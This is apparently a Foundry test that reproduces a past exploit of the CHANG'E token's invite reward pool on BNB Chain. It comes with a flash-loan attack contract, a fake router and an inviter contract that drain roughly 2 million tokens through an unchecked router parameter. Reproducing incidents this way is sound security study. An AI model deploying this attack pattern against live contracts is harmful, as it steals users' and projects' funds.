// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "../basetest.sol";

// @KeyInfo - Total Lost : 2,011,912.57 CHANG'E left the invite reward pool (all of it) and 5,893.37 USDT left the CHANG'E/USDT pair (6,293.88 -> 400.52); the attacker made 5,858.51 USDT
// Attacker : https://bscscan.com/address/0x8378337a55aa03a85023c8a7003202857c536231
// Attack Contract : https://bscscan.com/address/0xc8252c8302dd04851987a38b061c299f044a6393
// Vulnerable Contract : https://bscscan.com/address/0xcd0d033ca72be1c04a770fe05e7b2b5dbdaf4345 (swap helper proxy, safeSwapWithInvite)
// Attack Tx : https://bscscan.com/tx/0x3eC5bF22170DFC567fFe01f8C1f4B2fA87e2a9Cdf48c083cf34765525cca28ee

// @Info
// Vulnerable Contract Code : not verified (implementation 0xc148...d37f behind the swap helper, 0x5b15...d9d8 behind the reward pool)
// Victim : https://bscscan.com/address/0x4dda929704e6af16ab8345487c8ea5503fc9880f (invite reward pool proxy)
// Victim : https://bscscan.com/address/0x81ea55f33bf1ec9bf994a353d0c004f2528cc5f0 (CHANG'E/USDT PancakeSwap V2 pair)
// Flash loan : Lista DAO Moolah, 100 USDT, no fee

// @Analysis
// Twitter Guy : https://x.com/_sikk718/status/2136152986527412726
//
// Neither implementation is verified, so this is the behaviour seen in the trace. safeSwapWithInvite(router, path,
// amountIn, amountOutMin, _, to, deadline, inviter) pulls amountIn of path[0] from the caller, approves the router
// the CALLER names, calls router.swapExactTokensForTokensSupportingFeeOnTransferTokens(..., to = the helper), and
// treats the growth of its own path[1] balance as the bought amount. It sends 0.3% of it to a fee address and the
// rest to `to`, then tells the reward pool to pay 5% of that rest to the buyer and 20% (at most 100,000 CHANG'E a
// call) to the inviter out of the pool's CHANG'E. The router is not checked against PancakeSwap and the inviter is
// any address.
//
// The attacker's router does no swap: it moves the attacker's own CHANG'E into the helper. Each call costs 1 wei of
// USDT, returns the CHANG'E less 0.3% and adds 25% from the pool, so the balance compounds. The attacker borrows
// 100 USDT from Lista Moolah (no fee), buys CHANG'E with 99, repeats the call until poolBalance() is 0 (40 calls),
// sells everything into the pair and repays.
//
// The PoC runs the same sequence from a new contract, with its own router and inviter. Its profit equals the USDT
// the attack contract sent to the attacker, to the wei (5858.512565472497960840).

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IMoolah {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface IPancakeRouter {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface ISwapHelper {
    function safeSwapWithInvite(
        address router,
        address[] calldata path,
        uint256 amountIn,
        uint256 amountOutMin,
        uint256 unused,
        address to,
        uint256 deadline,
        address inviter
    ) external;
}

interface IRewardPool {
    function poolBalance() external view returns (uint256);
}

contract CHANGE_exp is BaseTestWithBalanceLog {
    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IERC20 constant CHANGE = IERC20(0xe84D65CA1D85C6d0B5491712e4297C051CFB71bB);
    address constant REWARD_POOL = 0x4DdA929704E6af16AB8345487c8Ea5503fC9880f;
    address constant PAIR = 0x81ea55f33bF1ec9bF994a353D0c004F2528cC5F0;

    CHANGEAttacker attackContract;

    function setUp() public {
        vm.createSelectFork("bsc", 141_037_953 - 1);
        attackContract = new CHANGEAttacker();
        attacker = address(attackContract);
        fundingToken = address(USDT);
        vm.label(address(USDT), "USDT");
        vm.label(address(CHANGE), "CHANG'E");
        vm.label(REWARD_POOL, "RewardPool");
        vm.label(PAIR, "CHANG'E/USDT pair");
        vm.label(0xcD0d033ca72be1C04A770Fe05E7B2b5dBdAF4345, "SwapHelper");
        vm.label(0x8F73b65B4caAf64FBA2aF91cC5D4a2A1318E5D8C, "Moolah");
        vm.label(0x10ED43C718714eb63d5aA57B78B54704E256024E, "PancakeSwap V2 Router");
    }

    function testExploit() public balanceLog {
        uint256 poolBefore = CHANGE.balanceOf(REWARD_POOL);
        uint256 pairBefore = USDT.balanceOf(PAIR);

        attackContract.attack();

        uint256 profit = USDT.balanceOf(address(attackContract));
        emit log_named_uint("safeSwapWithInvite calls", attackContract.calls());
        emit log_named_decimal_uint("reward pool CHANG'E before", poolBefore, 18);
        emit log_named_decimal_uint("reward pool CHANG'E after", CHANGE.balanceOf(REWARD_POOL), 18);
        emit log_named_decimal_uint("pair USDT before", pairBefore, 18);
        emit log_named_decimal_uint("pair USDT after", USDT.balanceOf(PAIR), 18);
        emit log_named_decimal_uint("attacker USDT profit", profit, 18);

        assertEq(attackContract.calls(), 40);
        assertEq(poolBefore, 2_011_912_574_590_301_200_878_681);
        assertEq(CHANGE.balanceOf(REWARD_POOL), 0);
        // The USDT Transfer from the attack contract to the attacker in the receipt of the attack tx.
        assertEq(profit, 5_858_512_565_472_497_960_840);
    }
}

// Stands in for a router: instead of swapping, moves its owner's whole path[1] balance to `to`.
contract CHANGEFakeRouter {
    address immutable owner = msg.sender;

    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256,
        uint256,
        address[] calldata path,
        address to,
        uint256
    ) external {
        IERC20 token = IERC20(path[1]);
        token.transferFrom(owner, to, token.balanceOf(owner));
    }
}

// The inviter: hands the inviter reward back to the attack contract.
contract CHANGEInviter {
    address immutable owner = msg.sender;

    function sweep(IERC20 token) external {
        token.transfer(owner, token.balanceOf(address(this)));
    }
}

contract CHANGEAttacker {
    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IERC20 constant CHANGE = IERC20(0xe84D65CA1D85C6d0B5491712e4297C051CFB71bB);
    IMoolah constant MOOLAH = IMoolah(0x8F73b65B4caAf64FBA2aF91cC5D4a2A1318E5D8C);
    IPancakeRouter constant PANCAKE = IPancakeRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    ISwapHelper constant HELPER = ISwapHelper(0xcD0d033ca72be1C04A770Fe05E7B2b5dBdAF4345);
    IRewardPool constant REWARD_POOL = IRewardPool(0x4DdA929704E6af16AB8345487c8Ea5503fC9880f);

    uint256 constant LOAN = 100 ether;
    uint256 constant BUY_IN = 99 ether;

    CHANGEFakeRouter immutable router = new CHANGEFakeRouter();
    CHANGEInviter immutable inviter = new CHANGEInviter();
    uint256 public calls;

    function attack() external {
        MOOLAH.flashLoan(address(USDT), LOAN, "");
    }

    function onMoolahFlashLoan(uint256 assets, bytes calldata) external {
        require(msg.sender == address(MOOLAH), "not Moolah");
        USDT.approve(address(PANCAKE), type(uint256).max);
        USDT.approve(address(HELPER), type(uint256).max);
        CHANGE.approve(address(PANCAKE), type(uint256).max);
        CHANGE.approve(address(router), type(uint256).max);

        // 1. Buy CHANG'E with 99 USDT on PancakeSwap.
        address[] memory path = new address[](2);
        (path[0], path[1]) = (address(USDT), address(CHANGE));
        PANCAKE.swapExactTokensForTokensSupportingFeeOnTransferTokens(BUY_IN, 0, path, address(this), block.timestamp);

        // 2. Each call passes the attacker's own CHANG'E through the helper as if it had been bought: it comes back
        //    less 0.3%, and the reward pool adds 5% for the buyer and 20% for the inviter.
        while (REWARD_POOL.poolBalance() > 0) {
            HELPER.safeSwapWithInvite(
                address(router), path, 1, 0, 0, address(this), block.timestamp, address(inviter)
            );
            inviter.sweep(CHANGE);
            calls++;
        }

        // 3. Sell all the CHANG'E into the pair; Moolah pulls the loan back after this callback returns.
        (path[0], path[1]) = (address(CHANGE), address(USDT));
        PANCAKE.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            CHANGE.balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
        USDT.approve(address(MOOLAH), assets);
    }
}
